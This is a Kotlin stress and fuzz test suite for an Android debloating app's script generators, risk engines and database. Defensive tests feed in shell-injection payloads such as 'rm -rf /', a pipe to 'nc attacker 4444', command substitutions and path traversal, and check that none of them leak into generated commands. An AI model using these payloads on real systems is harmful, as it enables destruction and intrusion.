// SPDX-License-Identifier: MIT
// Copyright (c) 2026 https://github.com/Konstrukturmx
package com.example

import android.content.Context
import androidx.room.Room
import androidx.sqlite.db.SupportSQLiteDatabase
import androidx.sqlite.db.SupportSQLiteOpenHelper
import androidx.sqlite.db.framework.FrameworkSQLiteOpenHelperFactory
import androidx.test.core.app.ApplicationProvider
import com.example.data.catalog.BloatCatalog
import com.example.data.catalog.FormFactorBloatPacks
import com.example.data.catalog.UadCatalogSyncer
import com.example.data.local.DebloatActionEntity
import com.example.data.local.MethodAttemptEntity
import com.example.data.local.PurgeDatabase
import com.example.data.local.UadCatalogEntryEntity
import com.example.data.preferences.UserPreferencesRepository
import com.example.data.scanner.DeviceCapabilityProber
import com.example.data.scanner.RiskTelemetryEngine
import com.example.data.scanner.SlowdownImpactEngine
import com.example.data.script.AdbScriptGenerator
import com.example.data.script.DnsBlocklistExporter
import com.example.data.script.FallbackCascadeEngine
import com.example.data.script.SystemlessModuleBuilder
import com.example.domain.model.AdbScriptFormat
import com.example.domain.model.AdbScriptMode
import com.example.domain.model.AppThemeMode
import com.example.domain.model.BloatIntel
import com.example.domain.model.CapabilityReport
import com.example.domain.model.DeviceFormFactor
import com.example.domain.model.DevicePackage
import com.example.domain.model.DnsExportFormat
import com.example.domain.model.ExecutionMethod
import com.example.domain.model.FallbackStepStatus
import com.example.domain.model.OemFamily
import com.example.domain.model.PackageCategory
import com.example.domain.model.PartitionType
import com.example.domain.model.SafetyTier
import com.example.domain.model.SnapshotPackageEntry
import kotlinx.coroutines.async
import kotlinx.coroutines.awaitAll
import kotlinx.coroutines.flow.first
import kotlinx.coroutines.test.runTest
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config
import java.io.ByteArrayInputStream
import java.util.zip.ZipInputStream
import kotlin.random.Random

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [36])
class PurgeStressAndFuzzTest {

    private lateinit var context: Context
    private lateinit var db: PurgeDatabase

    @Before
    fun setUp() {
        context = ApplicationProvider.getApplicationContext()
        db = Room.inMemoryDatabaseBuilder(context, PurgeDatabase::class.java)
            .allowMainThreadQueries()
            .build()
    }

    @After
    fun tearDown() {
        db.close()
    }

    private fun pkg(
        name: String,
        appName: String = name,
        isSystem: Boolean = true,
        isEnabled: Boolean = true,
        sourceDir: String = "/product/app/Test/Test.apk",
        partition: PartitionType = PartitionType.PRODUCT,
        trackers: List<String> = emptyList(),
        apkSize: Long = 8_000_000L
    ): DevicePackage {
        val risk = RiskTelemetryEngine.assessPackageRisk(
            packageName = name,
            requestedPermissions = listOf("android.permission.WAKE_LOCK"),
            componentNames = trackers,
            category = PackageCategory.OEM_BLOAT,
            isPersistent = false,
            isSystemApp = isSystem,
            lastUsedTimeMs = 0L,
            foregroundTime30dMs = 0L
        )
        return DevicePackage(
            packageName = name,
            appName = appName,
            versionName = "1.0",
            versionCode = 1L,
            apkSizeBytes = apkSize,
            splitCount = 0,
            partition = partition,
            sourceDir = sourceDir,
            isSystemApp = isSystem,
            isUpdatedSystemApp = false,
            isEnabled = isEnabled,
            isStopped = false,
            isPersistent = false,
            isDebuggable = false,
            hasLauncherIntent = !isSystem,
            hasBootReceiver = false,
            targetSdk = 35,
            minSdk = 24,
            uid = 10050,
            firstInstallTime = 10L,
            lastUpdateTime = 20L,
            lastUsedTimeMs = 0L,
            foregroundTime30dMs = 0L,
            requestedPermissionsCount = 1,
            dangerousPermissionsCount = 0,
            intel = BloatIntel(SafetyTier.RECOMMENDED, PackageCategory.OEM_BLOAT, "Test", "Impact", true),
            risk = risk
        )
    }

    // 1. Exhaustive 9 x Modes x Formats Matrix
    @Test
    fun exhaustiveScriptMatrixNeverCrashesAndPreservesRollbackSymmetry() {
        val targets = listOf("com.vendor.one", "com.vendor.two", "com.vendor.one")
        for (method in ExecutionMethod.entries) {
            for (mode in AdbScriptMode.entries) {
                val effective = AdbScriptGenerator.effectiveModeFor(mode, method)
                val inverse = AdbScriptGenerator.inverseModeFor(effective)

                for (format in AdbScriptFormat.entries) {
                    val forward = AdbScriptGenerator.generateScript(targets, mode, format, "Matrix Test", method)
                    val undo = AdbScriptGenerator.generateScript(targets, inverse, format, "UNDO Matrix", method)
                    assertTrue("Forward script empty for $method/$mode/$format", forward.isNotBlank())
                    assertTrue("Undo script empty for $method/$mode/$format", undo.isNotBlank())
                    assertFalse("Unexpected literal null in $method/$mode/$format", forward.replace("/dev/null", "").contains(Regex("\\bnull\\b")))
                    assertFalse("Unexpected literal null in undo $method/$mode/$format", undo.replace("/dev/null", "").contains(Regex("\\bnull\\b")))
                    // Duplicate target com.vendor.one must be deduplicated in emitted target lines
                    val isGuideOnly = method == ExecutionMethod.MAGISK_MODULE ||
                        method == ExecutionMethod.CANTA_HANDOFF ||
                        method == ExecutionMethod.DNS_SHIELD
                    val occurrences = forward.lines().count {
                        val t = it.trim()
                        if (isGuideOnly) {
                            t.startsWith("# ") && t.contains("target: com.vendor.one")
                        } else {
                            t.contains("com.vendor.one") && !t.startsWith("#") && !t.startsWith("REM") && !t.startsWith("echo") && !t.startsWith("Write-Host")
                        }
                    }
                    assertEquals("Duplicate target emitted for $method/$mode/$format", 1, occurrences)
                }

                // Undo script for SOFT_FREEZE must NEVER contain pm suspend
                if (method == ExecutionMethod.SOFT_FREEZE) {
                    val undoRaw = AdbScriptGenerator.generateScript(targets, inverse, AdbScriptFormat.RAW_COMMANDS, "Undo", method)
                    assertTrue(undoRaw.contains("pm unsuspend"))
                    assertFalse(undoRaw.contains("pm suspend --user 0"))
                }
                // Undo script for APPOPS_THROTTLE must NEVER re-apply ignore
                if (method == ExecutionMethod.APPOPS_THROTTLE) {
                    val undoRaw = AdbScriptGenerator.generateScript(targets, inverse, AdbScriptFormat.RAW_COMMANDS, "Undo", method)
                    assertTrue(undoRaw.contains("appops reset"))
                    assertFalse(undoRaw.contains("RUN_ANY_IN_BACKGROUND ignore"))
                }
            }
        }
    }

    // 2. Adversarial shell / injection payloads across ALL command builders
    @Test
    fun adversarialPackageNamesBlockedInAllCommandGenerators() {
        val payloads = listOf(
            "",
            "   ",
            "com.evil; rm -rf /",
            "com.evil && id",
            "com.evil | nc attacker 4444",
            "com.evil`whoami`",
            "com.evil\$(reboot)",
            "com.evil\nreboot",
            "com.evil\r\nreboot",
            "com.evil\" --flag",
            "com.evil' --flag",
            "../etc/passwd",
            "com.evil\u0000.safe",
            "a b c"
        )
        for (payload in payloads) {
            for (method in ExecutionMethod.entries) {
                val cmd = AdbScriptGenerator.singlePackageCommand(payload, AdbScriptMode.UNINSTALL_USER_0, method)
                val cascadeCmd = FallbackCascadeEngine.commandForMethod(payload, method, true)
                val cascadeRollback = FallbackCascadeEngine.rollbackForMethod(payload, method, true)

                val hasInjection = { s: String ->
                    s.contains("rm -rf") || s.contains("whoami") || s.contains("\$(reboot)") ||
                        s.contains("\nreboot") || s.contains("nc attacker") || s.contains("\n") ||
                        s.contains("com.evil")
                }
                assertFalse("Unsafe payload leaked in singlePackageCommand($method): $cmd", hasInjection(cmd))
                assertFalse("Unsafe payload leaked in FallbackCascadeEngine.commandForMethod($method): $cascadeCmd", hasInjection(cascadeCmd))
                assertFalse("Unsafe payload leaked in FallbackCascadeEngine.rollbackForMethod($method): $cascadeRollback", hasInjection(cascadeRollback))
            }
        }

        // Wireless ADB fuzz
        assertEquals("adb pair 192.168.x.x:PAIR_PORT 000000", AdbScriptGenerator.wirelessPairCommand("", "", ""))
        assertEquals("adb pair [::1]:5555 123456", AdbScriptGenerator.wirelessPairCommand("[::1]", "5555", "123456"))
        assertEquals("adb pair 192.168.x.x:9999 42", AdbScriptGenerator.wirelessPairCommand("1.2.3.4$(id)", "99x99", "4;2"))
        assertEquals("adb connect 192.168.x.x:CONNECT_PORT", AdbScriptGenerator.wirelessConnectCommand("  ", "abc"))
    }

    // 3. SystemlessModuleBuilder security (newline injection + path traversal + scale)
    @Test
    fun systemlessModuleBuilderPreventsShellInjectionAndHandlesScale() {
        val maliciousName = "Clean\nrm -rf /data/adb\n# injected"
        val badPathPkg = pkg("com.bad.path", sourceDir = "/system/../data/app/Evil/Evil.apk")
        val backslashPkg = pkg("com.win.pkg", sourceDir = "\\product\\priv-app\\Win\\Win.apk")
        val valid1 = pkg("com.ok.a", sourceDir = "/product/priv-app/Ok/base.apk")
        val valid2 = pkg("com.ok.b", sourceDir = "/product/priv-app/Ok/split.apk") // same dir -> dedup!

        val prop = SystemlessModuleBuilder.buildModuleProp(maliciousName, 2)
        val customize = SystemlessModuleBuilder.buildCustomizeSh(listOf("/product/priv-app/Ok"), maliciousName)

        assertFalse("Newline injection leaked into module.prop!\n$prop", prop.contains("\nrm -rf"))
        assertFalse("Newline injection leaked into customize.sh!\n$customize", customize.contains("\nrm -rf"))

        val paths = SystemlessModuleBuilder.extractSystemReplacePaths(listOf(badPathPkg, backslashPkg, valid1, valid2))
        assertFalse("Traversal path accepted in extractSystemReplacePaths: $paths", paths.any { it.contains("..") })
        assertEquals("Duplicate directory should deduplicate", 1, paths.count { it == "/product/priv-app/Ok" })

        // Scale test: 100 unique system apps -> valid ZIP with zero duplicate entry names
        val many = (1..100).map { i ->
            pkg("com.scale.app$i", sourceDir = "/product/app/App$i/App$i.apk")
        }
        val zipBytes = SystemlessModuleBuilder.buildModuleZipBytes("Scale100", many)
        val entryNames = mutableSetOf<String>()
        var totalEntries = 0
        ZipInputStream(ByteArrayInputStream(zipBytes)).use { zis ->
            var entry = zis.nextEntry
            while (entry != null) {
                assertTrue("Duplicate zip entry: ${entry.name}", entryNames.add(entry.name))
                totalEntries++
                entry = zis.nextEntry
            }
        }
        assertEquals(104, totalEntries) // module.prop + customize.sh + updater-script + README-ROLLBACK.txt + 100 .replace
    }

    // 4. RiskTelemetryEngine missing foregroundTime regression test
    @Test
    fun riskTelemetryDoesNotPenalizeMissingForegroundTimeOnRecentlyUsedApp() {
        val now = System.currentTimeMillis()
        val withNullFg = RiskTelemetryEngine.assessPackageRisk(
            packageName = "com.example.recent",
            requestedPermissions = listOf("android.permission.WAKE_LOCK", "android.permission.RECEIVE_BOOT_COMPLETED"),
            componentNames = emptyList(),
            category = PackageCategory.USER_APP,
            isPersistent = false,
            isSystemApp = false,
            lastUsedTimeMs = now - 60_000L, // used 1 min ago!
            foregroundTime30dMs = null // missing from UsageStatsManager
        )
        assertFalse(
            "Recently used app with null foregroundTime30dMs was falsely penalized: ${withNullFg.signals}",
            withNullFg.signals.any { it.contains("Low usage") }
        )

        val withActualLowFg = RiskTelemetryEngine.assessPackageRisk(
            packageName = "com.example.recent",
            requestedPermissions = listOf("android.permission.WAKE_LOCK", "android.permission.RECEIVE_BOOT_COMPLETED"),
            componentNames = emptyList(),
            category = PackageCategory.USER_APP,
            isPersistent = false,
            isSystemApp = false,
            lastUsedTimeMs = now - 60_000L,
            foregroundTime30dMs = 30_000L // genuinely < 5 min
        )
        assertTrue(withActualLowFg.signals.any { it.contains("Low usage") })
        assertTrue(withActualLowFg.score > withNullFg.score)
    }

    // 5. Randomized 500-iteration Property/Fuzz test on SlowdownImpactEngine + RiskTelemetryEngine
    @Test
    fun fuzzSlowdownAndRiskEngines500IterationsMaintainAllInvariants() {
        val rng = Random(42)
        val permsPool = listOf(
            "android.permission.WAKE_LOCK",
            "android.permission.RECEIVE_BOOT_COMPLETED",
            "android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS",
            "android.permission.ACCESS_BACKGROUND_LOCATION",
            "android.permission.FOREGROUND_SERVICE",
            "android.permission.FOREGROUND_SERVICE_LOCATION",
            "com.google.android.gms.permission.AD_ID",
            "android.permission.PACKAGE_USAGE_STATS",
            "android.permission.SYSTEM_ALERT_WINDOW"
        )
        val compPool = listOf(
            "com.appsflyer.Receiver",
            "com.adjust.sdk.Service",
            "com.facebook.ads.AdView",
            "com.google.firebase.analytics.Analytics",
            "com.miui.analytics.Core",
            "com.mopub.MobileAds",
            "com.dynatrace.Agent",
            "io.sentry.InitProvider",
            "com.example.normal.MainActivity"
        )
        val buckets = listOf(null, -1, 0, 5, 10, 20, 30, 40, 45, 999)
        val now = 1_750_000_000_000L
        val lastUsedPool = listOf(null, -1000L, 0L, now - 40L * 86_400_000L, now - 30L * 86_400_000L, now - 1000L, now + 86_400_000L)

        repeat(500) { i ->
            val perms = permsPool.filter { rng.nextBoolean() }
            val comps = compPool.filter { rng.nextBoolean() }
            val cat = PackageCategory.entries[rng.nextInt(PackageCategory.entries.size)]
            val tier = SafetyTier.entries[rng.nextInt(SafetyTier.entries.size)]
            val ff = DeviceFormFactor.entries[rng.nextInt(DeviceFormFactor.entries.size)]
            val bucket = buckets[rng.nextInt(buckets.size)]
            val lastUsed = lastUsedPool[rng.nextInt(lastUsedPool.size)]
            val fg = if (rng.nextBoolean()) null else rng.nextLong(-100L, 600_000_000L)
            val isEnabled = rng.nextBoolean()
            val isPersistent = rng.nextBoolean()
            val isSystem = rng.nextBoolean()
            val hasBoot = perms.any { it.endsWith("RECEIVE_BOOT_COMPLETED") }
            val apkSize = when (rng.nextInt(5)) {
                0 -> 0L
                1 -> -500L
                2 -> 500_000L
                3 -> 150_000_000L
                else -> 5_000_000_000L
            }
            val splitCount = rng.nextInt(0, 30)

            val risk = RiskTelemetryEngine.assessPackageRisk(
                packageName = "com.fuzz.app$i",
                requestedPermissions = perms,
                componentNames = comps,
                category = cat,
                isPersistent = isPersistent,
                isSystemApp = isSystem,
                lastUsedTimeMs = lastUsed,
                foregroundTime30dMs = fg
            )
            assertTrue("Risk out of range: ${risk.score}", risk.score in 0..100)
            assertEquals("Duplicate trackers in ${risk.detectedTrackers}", risk.detectedTrackers.size, risk.detectedTrackers.distinct().size)
            assertTrue("Signals must never be empty", risk.signals.isNotEmpty())

            val intel = BloatIntel(
                safetyTier = tier,
                category = cat,
                summary = "Fuzz",
                impactNote = "Impact",
                isCurated = rng.nextBoolean(),
                neededBy = List(rng.nextInt(0, 5)) { "com.dep.$it" }
            )
            val slowdown = SlowdownImpactEngine.assess(
                packageName = "com.fuzz.app$i",
                apkSizeBytes = apkSize,
                splitCount = splitCount,
                isEnabled = isEnabled,
                isPersistent = isPersistent,
                isSystemApp = isSystem,
                hasBootReceiver = hasBoot,
                intel = intel,
                risk = risk,
                lastUsedTimeMs = lastUsed,
                foregroundTime30dMs = fg,
                standbyBucket = bucket,
                targetFormFactor = ff,
                nowMs = now
            )

            assertTrue("bg=${slowdown.backgroundScore}", slowdown.backgroundScore in 0..25)
            assertTrue("power=${slowdown.powerRadioScore}", slowdown.powerRadioScore in 0..20)
            assertTrue("tracker=${slowdown.trackerScore}", slowdown.trackerScore in 0..20)
            assertTrue("footprint=${slowdown.footprintScore}", slowdown.footprintScore in 0..15)
            assertTrue("dormancy=${slowdown.dormancyScore}", slowdown.dormancyScore in 0..20)
            assertTrue("composite=${slowdown.compositeScore}", slowdown.compositeScore in 0..100)
            assertTrue("ram=${slowdown.estimatedRamPressureMb}", slowdown.estimatedRamPressureMb in 0..360)
            if (!isEnabled) {
                assertTrue("Disabled composite > 15: ${slowdown.compositeScore}", slowdown.compositeScore <= 15)
                assertEquals(0, slowdown.estimatedRamPressureMb)
            }
        }
    }

    // 6. Full 9-step Fallback Cascade exhaustion test (never loops, cleanly ends at null)
    @Test
    fun fallbackCascadeExhaustsAll9StepsCleanlyWithoutLooping() {
        val sample = pkg("com.oem.stub", isSystem = true)
        val cap = CapabilityReport(
            detectedFormFactor = DeviceFormFactor.PHONE,
            detectedOem = OemFamily.SAMSUNG,
            hasRootBinary = true,
            hasShizukuInstalled = true,
            hasCantaInstalled = true,
            hasWifiIp = true,
            recommendedPrimaryMethod = ExecutionMethod.ROOT
        )

        val failed = mutableSetOf<String>()
        val seen = mutableListOf<ExecutionMethod>()
        while (true) {
            val steps = FallbackCascadeEngine.buildCascade(sample, cap, failedMethods = failed)
            val next = FallbackCascadeEngine.nextRecommendedMethod(steps) ?: break
            assertFalse("Cascade looped on $next", next in seen)
            seen.add(next)
            failed.add(next.name)
            assertTrue("Infinite loop guard triggered", seen.size <= 9)
        }
        assertEquals(9, seen.size)
        assertEquals(ExecutionMethod.ROOT, seen.first())
        assertEquals(ExecutionMethod.GUIDED, seen.last())

        // User app marks MAGISK_MODULE as BLOCKED
        val userPkg = pkg("com.user.app", isSystem = false, sourceDir = "/data/app/x/base.apk")
        val userSteps = FallbackCascadeEngine.buildCascade(userPkg, cap)
        assertEquals(FallbackStepStatus.BLOCKED, userSteps.first { it.method == ExecutionMethod.MAGISK_MODULE }.status)
    }

    // 7. JSON fuzzing & 2,000-entry UAD catalog stress test
    @Test
    fun jsonParsersSurviveCorruptPayloadsAnd2000EntryUadCatalog() {
        val corruptInputs = listOf(
            "",
            "   ",
            "null",
            "123",
            "true",
            "{}",
            "[]",
            "{\"packages\": \"not-an-array\"}",
            "{\"packages\": [null, 42, {}, \"valid.pkg\"]}",
            "{\"disabledPackages\": \"wrong\"}",
            "{\"disabledPackages\": [null, {\"packageName\": \"\"}, {\"packageName\": \"bad;cmd\"}]}",
            "{\"com.a\": \"not-an-object\"}",
            "{\"com.a\": {\"dependencies\": 123, \"neededBy\": null}}"
        )
        for (input in corruptInputs) {
            AdbScriptGenerator.parseProfileJson(input)
            AdbScriptGenerator.parseStateBackupJson(input)
            AdbScriptGenerator.decodeSnapshotManifest(input)
            UadCatalogSyncer.parseUadListsJson(input)
        }

        val bigJson = buildString {
            append("{")
            for (i in 1..2000) {
                if (i > 1) append(",")
                append("\"com.big.pkg$i\":{\"list\":\"Oem\",\"removal\":\"Recommended\",\"description\":\"Entry $i\",\"dependencies\":[\"com.base\"],\"neededBy\":[]}")
            }
            append("}")
        }
        val parsed = UadCatalogSyncer.parseUadListsJson(bigJson, "Stress")
        assertEquals(2000, parsed.size)
        assertEquals("com.big.pkg1", parsed.first().packageName)
    }

    // 8. Snapshot diff symmetry + round-trip manifest serialization with Unicode
    @Test
    fun snapshotDiffIsSymmetricAndManifestRoundTripsUnicode() {
        val pkgs = listOf(
            pkg("com.uni.a", appName = "App 🚀 \"Quoted\" \\ Slash | Pipe"),
            pkg("com.uni.b", appName = "日本語アプリ", isEnabled = false, apkSize = 500_000L)
        )
        val encoded = AdbScriptGenerator.encodeSnapshotManifest(pkgs)
        val decoded = AdbScriptGenerator.decodeSnapshotManifest(encoded)
        assertEquals(2, decoded.size)
        assertEquals("App 🚀 \"Quoted\" \\ Slash | Pipe", decoded[0].appName)
        assertEquals("日本語アプリ", decoded[1].appName)
        assertFalse(decoded[1].isEnabled)

        val emptyDiff = AdbScriptGenerator.computeSnapshotDiff("A", 80, decoded, "A", 80, decoded)
        assertEquals(0, emptyDiff.packageDelta)
        assertEquals(0L, emptyDiff.bytesDelta)
        assertEquals(0, emptyDiff.cleanlinessDelta)
        assertTrue(emptyDiff.removed.isEmpty() && emptyDiff.added.isEmpty() && emptyDiff.disabled.isEmpty() && emptyDiff.reEnabled.isEmpty())

        val forward = AdbScriptGenerator.computeSnapshotDiff("Empty", 100, emptyList(), "Full", 65, decoded)
        val reverse = AdbScriptGenerator.computeSnapshotDiff("Full", 65, decoded, "Empty", 100, emptyList())
        assertEquals(forward.added.size, reverse.removed.size)
        assertEquals(forward.bytesDelta, -reverse.bytesDelta)
        assertEquals(forward.cleanlinessDelta, -reverse.cleanlinessDelta)
    }

    // 9. DnsBlocklistExporter exhaustive format checks
    @Test
    fun dnsExporterProducesValidSyntaxAcrossAllFormatsAndDeduplicates() {
        val p1 = pkg("com.ad.one", trackers = listOf("com.appsflyer.A", "com.google.firebase.analytics.B"))
        val p2 = pkg("com.ad.two", trackers = listOf("com.appsflyer.C", "com.miui.analytics.D"))

        for (format in DnsExportFormat.entries) {
            val emptyOut = DnsBlocklistExporter.exportBlocklist(emptyList(), format, "Empty")
            val emptyDomains = emptyOut.lines().filter { it.isNotBlank() && !it.startsWith("#") }
            assertTrue("Baseline domains missing for $format", emptyDomains.isNotEmpty())

            val out = DnsBlocklistExporter.exportBlocklist(listOf(p1, p2), format, "Multi")
            val ruleLines = out.lines().filter { it.isNotBlank() && !it.startsWith("#") }
            assertEquals("Duplicate rules in $format", ruleLines.size, ruleLines.distinct().size)

            when (format) {
                DnsExportFormat.ADGUARD_NEXTDNS -> assertTrue(ruleLines.all { it.startsWith("||") && it.endsWith("^") })
                DnsExportFormat.HOSTS_FILE -> assertTrue(ruleLines.all { it.startsWith("0.0.0.0 ") && !it.contains("http") })
                DnsExportFormat.PIHOLE_DOMAINS, DnsExportFormat.RETHINK_DOMAINS -> assertTrue(ruleLines.all { !it.contains(" ") && it.contains(".") })
            }
        }
    }

    // 10. BloatCatalog & FormFactorBloatPacks full coverage sanity check
    @Test
    fun bloatCatalogAndFormFactorPacksNeverCrashAcrossAllFormFactors() {
        val testPkgs = listOf(
            "android",
            "com.android.systemui",
            "com.google.android.tvrecommendations",
            "com.google.android.tvlauncher",
            "com.google.android.projection.gearhead",
            "com.amazon.client.metrics",
            "com.facebook.services",
            "com.miui.analytics",
            "com.samsung.android.rubin.app",
            "com.aura.oobe.carrier",
            "com.unknown.user.app"
        )
        for (ff in DeviceFormFactor.entries) {
            for (pkgName in testPkgs) {
                val intel = BloatCatalog.classifyPackage(
                    packageName = pkgName,
                    isSystemApp = pkgName != "com.unknown.user.app",
                    isPersistent = pkgName == "android",
                    partition = if (pkgName == "com.unknown.user.app") PartitionType.DATA_USER else PartitionType.SYSTEM,
                    hasBootReceiver = false,
                    targetFormFactor = ff
                )
                assertTrue(intel.summary.isNotBlank())
                assertTrue(intel.impactNote.isNotBlank())
            }
        }
        assertNotNull(FormFactorBloatPacks.lookup("com.google.android.tvlauncher", DeviceFormFactor.TV))
        assertEquals(SafetyTier.UNSAFE, BloatCatalog.classifyPackage("android", true, true, PartitionType.SYSTEM, false).safetyTier)
        assertEquals(SafetyTier.UNSAFE, BloatCatalog.classifyPackage("com.android.systemui", true, true, PartitionType.SYSTEM, false).safetyTier)
    }

    // 11. Room concurrency stress & UserPreferencesRepository round-trip
    @Test
    fun roomConcurrentWritesAndPreferencesRoundTripSucceed() = runTest {
        val dao = db.debloatDao()

        val jobs = (1..40).map { i ->
            async {
                dao.insertAction(
                    DebloatActionEntity(
                        packageName = "com.conc.pkg$i",
                        appName = "Conc $i",
                        actionType = "ADB_SCRIPT",
                        safetyTier = "RECOMMENDED",
                        apkSizeBytes = i * 100L,
                        adbRollbackCommand = "adb shell pm enable com.conc.pkg$i",
                        notes = "Batch $i"
                    )
                )
                dao.insertMethodAttempt(
                    MethodAttemptEntity(
                        packageName = "com.conc.pkg$i",
                        method = ExecutionMethod.entries[i % ExecutionMethod.entries.size].name,
                        outcome = if (i % 2 == 0) "APPLIED" else "FAILED",
                        errorNote = "err $i"
                    )
                )
            }
        }
        jobs.awaitAll()
        assertEquals(40, dao.observeActions().first().size)
        assertEquals(40, dao.observeMethodAttempts().first().size)

        // Large UAD replace + clear
        val bulk = (1..1000).map { i ->
            UadCatalogEntryEntity("com.bulk.$i", "Misc", "Recommended", "Bulk $i", "", "", "Stress")
        }
        dao.replaceUadEntries(bulk)
        assertEquals(1000, dao.countUadEntries())
        dao.replaceUadEntries(emptyList())
        assertEquals(0, dao.countUadEntries())

        // DataStore round-trip
        val prefs = UserPreferencesRepository(context)
        prefs.setSafetyLock(false)
        prefs.setExpertMode(true)
        prefs.setDefaultExecutionMethod(ExecutionMethod.APPOPS_THROTTLE)
        prefs.setDefaultAdbMode(AdbScriptMode.SUSPEND_USER_0)
        prefs.setThemeMode(AppThemeMode.LIGHT)
        prefs.setUadSyncStats(123456789L, 4321)
        prefs.setTargetFormFactorOverride(DeviceFormFactor.TV)

        val saved = prefs.preferencesFlow.first()
        assertFalse(saved.safetyLockEnabled)
        assertTrue(saved.expertModeEnabled)
        assertEquals(ExecutionMethod.APPOPS_THROTTLE, saved.defaultExecutionMethod)
        assertEquals(AdbScriptMode.SUSPEND_USER_0, saved.defaultAdbMode)
        assertEquals(AppThemeMode.LIGHT, saved.themeMode)
        assertEquals(123456789L, saved.lastUadSyncTimeMs)
        assertEquals(4321, saved.uadRuleCount)
        assertEquals(DeviceFormFactor.TV, saved.targetFormFactorOverride)

        // Clear override -> null
        prefs.setTargetFormFactorOverride(null)
        assertNull(prefs.preferencesFlow.first().targetFormFactorOverride)
    }

    // 12. Migration idempotency check (calling MIGRATION_1_2 creates valid schema; calling MIGRATION_2_3 twice doesn't crash)
    @Test
    fun migration2To3IsIdempotentAndPreservesExistingLogs() {
        val dbName = "idempotent_mig_test.db"
        context.deleteDatabase(dbName)
        val helper = FrameworkSQLiteOpenHelperFactory().create(
            SupportSQLiteOpenHelper.Configuration.builder(context)
                .name(dbName)
                .callback(object : SupportSQLiteOpenHelper.Callback(2) {
                    override fun onCreate(db: SupportSQLiteDatabase) {
                        db.execSQL("CREATE TABLE IF NOT EXISTS dummy (id INTEGER PRIMARY KEY)")
                    }
                    override fun onUpgrade(db: SupportSQLiteDatabase, oldVersion: Int, newVersion: Int) = Unit
                })
                .build()
        )
        val sqlite = helper.writableDatabase
        PurgeDatabase.MIGRATION_2_3.migrate(sqlite)
        sqlite.execSQL("INSERT INTO method_attempt_logs (packageName, method, outcome, errorNote, timestamp) VALUES ('com.keep', 'ADB', 'FAILED', 'note', 99)")
        PurgeDatabase.MIGRATION_2_3.migrate(sqlite) // second run must be safe
        sqlite.query("SELECT packageName FROM method_attempt_logs").use { c ->
            assertTrue(c.moveToFirst())
            assertEquals("com.keep", c.getString(0))
        }
        sqlite.close()
        context.deleteDatabase(dbName)
    }
}
